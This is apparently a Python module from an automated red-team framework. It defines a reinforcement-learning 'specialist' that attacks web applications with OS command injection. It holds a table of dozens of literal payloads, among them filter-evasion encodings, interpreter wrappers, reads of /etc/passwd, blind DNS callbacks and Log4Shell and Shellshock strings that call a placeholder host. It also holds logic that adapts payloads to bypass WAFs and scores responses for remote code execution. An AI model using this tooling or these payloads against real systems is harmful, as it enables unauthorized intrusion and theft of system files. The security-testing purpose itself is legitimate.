"""ARES - Command Injection Specialist (CMDi)
=============================================
This specialist masters OS command injection — the art of making a web
server execute operating system commands through user input.

HOW COMMAND INJECTION WORKS:
  A vulnerable web app does something like: shell_exec("ping " + user_input)
  If user_input is "8.8.8.8; id" the server runs: ping 8.8.8.8; id
  The semicolon separates two commands — 'id' runs and shows the user ID.
  If we see "uid=33(www-data)" in the response, we have Remote Code Execution.

WHY A SPECIALIST:
  There are 65+ different ways to inject commands, and each one is blocked
  by different filters. A WAF might block semicolons but not newlines.
  A filter might block backticks but not $() substitution.
  This specialist learns WHICH bypass works against WHICH defense
  through reinforcement learning.

STATE SPACE (5 dimensions, ~300 unique states):
  1. filter_level: none/basic/moderate/heavy (how many chars are blocked)
  2. encoding:     raw/url/double_url (what encoding bypasses the filter)
  3. os_family:    nix/win (Linux vs Windows commands)
  4. param_type:   exec/file/gen/unk (is the param likely a command param?)
  5. last_response: rce/err/blk/nul (what happened on our last attempt)

ACTION SPACE (67 techniques from exploit taxonomy):
  Separators:    ; | || & && %0a (newline) %0d%0a (CRLF)
  Substitution:  `cmd` $(cmd) ${IFS}cmd
  Encoding:      URL, double URL, hex, octal, base64, unicode
  Globbing:      /bin/i? {id,} /bin/[i]d
  IFS:           ${IFS} %09 (tab) < (redirect)
  Concatenation: i''d  i\\d  a=i;b=d;$a$b
  Wrappers:      python3, perl, ruby, php, awk, find -exec
  Blind:         sleep, DNS callback, HTTP callback
  Windows:       cmd /c, powershell -c, certutil
  CVEs:          Shellshock, Log4Shell, Spring4Shell, PHP-CGI
"""

from __future__ import annotations
import urllib.parse
from typing import Optional

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_curriculum, get_all_payloads


class CMDiSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'cmdi'
    SPECIALIST_NAME = 'Command Injection'
    ATTACK_CLASS = 'command_injection'

    # Pull techniques from master taxonomy
    _TAXONOMY = get_curriculum('cmdi', max_difficulty=5)
    AVAILABLE_ACTIONS = [t.id.split('.')[-1] + '_' + t.category for t in _TAXONOMY] + [
        'semicolon_inject', 'pipe_inject', 'double_pipe',
        'ampersand_inject', 'double_ampersand', 'backtick_inject',
        'dollar_paren', 'newline_inject', 'crlf_inject',
        'env_var_inject', 'wildcard_inject', 'concatenation',
        'hex_encode', 'base64_wrap', 'probe_filter',
        # New from taxonomy
        'octal_encode', 'double_url_encode', 'unicode_encode',
        'python_wrapper', 'perl_wrapper', 'ruby_wrapper',
        'php_wrapper', 'awk_wrapper', 'find_exec',
        'brace_expand', 'char_class', 'ifs_tab',
        'quote_concat', 'backslash_concat', 'var_concat',
        'sleep_blind', 'dns_blind',
        'win_cmd', 'win_powershell',
        'log4shell', 'shellshock', 'php_cgi_inject',
    ]
    # Deduplicate
    AVAILABLE_ACTIONS = list(dict.fromkeys(AVAILABLE_ACTIONS))

    SEED_PAYLOADS = get_all_payloads('cmdi')[:50] or [
        'id', '; id', '| id', '$(id)', '`id`', '\nid', '%0aid',
        '|| id', '& id', '&& id', '; sleep 5', '| sleep 5',
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'semicolon_inject': '; id',
        'pipe_inject': '| id',
        'double_pipe': '|| id',
        'ampersand_inject': '& id',
        'double_ampersand': '&& id',
        'backtick_inject': '`id`',
        'dollar_paren': '$(id)',
        'newline_inject': '%0aid',
        'crlf_inject': '%0d%0aid',
        'env_var_inject': ';${IFS}id',
        'wildcard_inject': '/bin/i?',
        'concatenation': "i''d",
        'hex_encode': "$'\\x69\\x64'",
        'base64_wrap': 'echo aWQ=|base64 -d|sh',
        'probe_filter': 'aaa',
        # Extended from taxonomy
        'octal_encode': "$(printf '\\151\\144')",
        'double_url_encode': '%2569%2564',
        'unicode_encode': '\\uff1b id',
        'python_wrapper': "python3 -c \"__import__('os').system('id')\"",
        'perl_wrapper': 'perl -e \'system("id")\'',
        'ruby_wrapper': 'ruby -e \'system("id")\'',
        'php_wrapper': 'php -r \'system("id");\'',
        'awk_wrapper': 'awk \'BEGIN{system("id")}\'',
        'find_exec': 'find / -name passwd -exec cat {} \\;',
        'brace_expand': '{id,}',
        'char_class': '/bin/[i]d',
        'ifs_tab': 'cat%09/etc/passwd',
        'quote_concat': "w'h'o'a'm'i",
        'backslash_concat': 'c\\at /etc/passwd',
        'var_concat': 'a=i;b=d;$a$b',
        'sleep_blind': '; sleep 5',
        'dns_blind': '; nslookup CALLBACK',
        'win_cmd': '& whoami',
        'win_powershell': '; powershell -c "whoami"',
        'log4shell': '${jndi:ldap://CALLBACK/a}',
        'shellshock': '() { :; }; echo; /bin/id',
        'php_cgi_inject': '?-s',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        filter_type = self._detect_filter_level(ctx)
        encoding = self._best_encoding(ctx)
        os_fam = self._detect_os(ctx)
        param = self._classify_param(ctx)
        resp = self._classify_response(ctx)
        return f'f{filter_type}_e{encoding}_o{os_fam}_p{param}_r{resp}'

    def _detect_filter_level(self, ctx: AttackContext) -> str:
        blocked = self.specialty_knowledge.get('blocked_chars', [])
        n = len(blocked)
        if n == 0: return 'none'
        if n <= 2: return 'basic'
        if n <= 4: return 'moderate'
        return 'heavy'

    def _best_encoding(self, ctx: AttackContext) -> str:
        return self.specialty_knowledge.get('best_encoding', 'raw')

    def _detect_os(self, ctx: AttackContext) -> str:
        banners = ctx.banners or {}
        headers = ctx.headers or {}
        combined = str(banners) + str(headers)
        if 'windows' in combined.lower() or 'iis' in combined.lower():
            return 'win'
        return 'nix'

    def _classify_param(self, ctx: AttackContext) -> str:
        params = ctx.params or []
        if not params:
            return 'unk'
        exec_params = ['cmd', 'exec', 'command', 'run', 'action', 'do']
        for p in params:
            if any(e in p.lower() for e in exec_params):
                return 'exec'
        file_params = ['file', 'path', 'page', 'include']
        for p in params:
            if any(f in p.lower() for f in file_params):
                return 'file'
        return 'gen'

    def _classify_response(self, ctx: AttackContext) -> str:
        last = self.attack_history[-1] if self.attack_history else None
        if not last:
            return 'unk'
        if last.fitness_score >= 0.9:
            return 'rce'
        if last.fitness_score >= 0.5:
            return 'err'
        if last.fitness_score >= 0.2:
            return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'id')

        # Apply encoding if needed
        best_enc = self.specialty_knowledge.get('best_encoding')
        if best_enc == 'url':
            base = urllib.parse.quote(base)
        elif best_enc == 'double_url':
            base = urllib.parse.quote(urllib.parse.quote(base))

        # Check if evolution found a better variant
        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'cmd'
        return Payload(
            type='cmdi', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # RCE detection
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Command output indicators
        if any(w in body for w in ['www-data', 'apache', 'nobody', 'root']):
            result.fitness_score = 0.9
            result.reward = 8.0
            result.success = True
            return result

        # Time-based detection (sleep worked)
        duration = response.get('duration', 0)
        if duration > 4.5:
            result.fitness_score = 0.85
            result.reward = 7.0
            result.learned_facts['time_based_works'] = True
            return result

        # Error with path disclosure
        if status == 500 or 'error' in body.lower():
            result.fitness_score = 0.4
            result.reward = 1.0
            if '/var/www' in body or '/usr/' in body:
                result.fitness_score = 0.5
                result.learned_facts['path_disclosed'] = True

        # WAF/filter block detection
        if any(w in body.lower() for w in ['blocked', 'forbidden', 'denied', 'filtered']):
            result.fitness_score = 0.2
            result.reward = -0.5
            result.learned_facts.setdefault('blocked_chars', [])

        # No useful response
        if result.fitness_score == 0:
            result.reward = -1.0

        return result
